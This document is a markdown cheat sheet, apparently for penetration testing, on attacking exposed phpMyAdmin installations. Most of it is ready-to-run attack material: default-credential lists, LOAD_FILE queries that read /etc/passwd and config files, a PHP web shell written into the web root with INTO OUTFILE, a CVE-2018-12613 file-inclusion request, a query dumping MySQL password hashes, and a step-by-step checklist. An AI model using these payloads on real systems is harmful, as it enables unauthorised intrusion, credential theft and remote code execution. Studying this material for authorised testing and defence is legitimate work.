# 🐬 phpMyAdmin Security Testing

## Overview

phpMyAdmin is a web-based MySQL administration tool. Exposed instances often have default credentials, allow file reads/writes, and can lead to RCE via SQL queries.

---

## Discovery

```bash
# Common phpMyAdmin paths
/phpmyadmin
/phpmyadmin/
/phpMyAdmin
/phpMyAdmin/
/pma
/PMA
/mysql
/admin/phpmyadmin
/db/phpmyadmin
/database

# Shodan
http.title:"phpMyAdmin" hostname:target.com
```

---

## Authentication Bypass Techniques

```bash
# CVE-2006-5116 – Blank password bypass (very old)
# Try empty password for root

# Default credentials
root:
root:root
root:password
root:mysql
admin:admin
pma:pma

# CVE-2012-1150 – Setup script creates session without auth
http://target.com/phpmyadmin/scripts/setup.php
```

---

## File Read via SQL

```sql
-- Read /etc/passwd
SELECT LOAD_FILE('/etc/passwd');

-- Read PHP config
SELECT LOAD_FILE('/var/www/html/config.php');
SELECT LOAD_FILE('/etc/mysql/my.cnf');
```

---

## File Write → PHP Web Shell

```sql
-- Write webshell (requires FILE privilege + writable web root)
SELECT '<?php system($_GET["cmd"]); ?>'
INTO OUTFILE '/var/www/html/shell.php';

-- Then access:
-- http://target.com/shell.php?cmd=id
```

---

## RCE via phpMyAdmin Setup (CVE-2018-12613)

```bash
# Local file inclusion in phpMyAdmin setup
# Affects phpMyAdmin 4.8.0 and 4.8.1
GET /phpmyadmin/index.php?target=db_sql.php%253f/../../../../etc/passwd
```

---

## Enumerate via SQL Queries

```sql
-- Version info
SELECT @@version;
SELECT VERSION();

-- Current user and privileges
SELECT CURRENT_USER();
SELECT user, host, authentication_string FROM mysql.user;

-- Check FILE privilege
SHOW GRANTS FOR CURRENT_USER();

-- List databases
SHOW DATABASES;

-- List tables
SHOW TABLES FROM target_db;
```

---

## phpMyAdmin CVE History

| CVE | Description |
|---|---|
| CVE-2018-12613 | LFI in index.php target parameter |
| CVE-2019-18622 | SQL injection in Designer |
| CVE-2020-26935 | SQL injection in search |
| CVE-2019-12922 | CSRF leading to server deletion |

---

## Checklist

- [ ] Find phpMyAdmin via common paths and Shodan
- [ ] Try default credentials (root with empty password)
- [ ] Check version for known CVEs
- [ ] Test `SELECT LOAD_FILE('/etc/passwd')` for file read
- [ ] Test `SELECT INTO OUTFILE` for file write
- [ ] Check for LFI via CVE-2018-12613
- [ ] Enumerate databases and look for interesting tables (users, credentials)
- [ ] Check if anonymous access is allowed

---

## References

- [phpMyAdmin CVEs](https://www.phpmyadmin.net/security/)
- [HackTricks - phpMyAdmin](https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/phpmyadmin)
